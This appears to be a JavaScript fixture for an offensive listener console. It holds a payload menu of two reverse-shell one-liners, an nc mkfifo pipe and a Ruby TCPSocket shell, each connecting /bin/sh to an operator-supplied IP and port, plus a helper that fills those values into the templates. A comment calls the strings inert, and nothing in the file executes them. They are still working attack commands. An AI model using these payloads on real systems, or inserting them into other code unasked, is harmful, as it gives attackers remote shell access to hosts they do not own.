// Operator-side payload menu for a listener console (regression fixture).
// The strings are inert text: nothing here opens a socket or runs a command.
const SHELL_DB = {
  "nc mkfifo": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {IP} {PORT} >/tmp/f",
  "Ruby": "ruby -rsocket -e'f=TCPSocket.open(\"{IP}\",{PORT}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
};

export function spawnListenerTab() {
  const tabsEl = document.getElementById("catcher-tabs");
  return tabsEl;
}

export function copyListenerCommand() {
  return document.getElementById("gen-listener-output")?.textContent || "";
}

export function fillShell(name, ip, port) {
  return (SHELL_DB[name] || "").replace(/\{IP\}/g, ip).replace(/\{PORT\}/g, port);
}
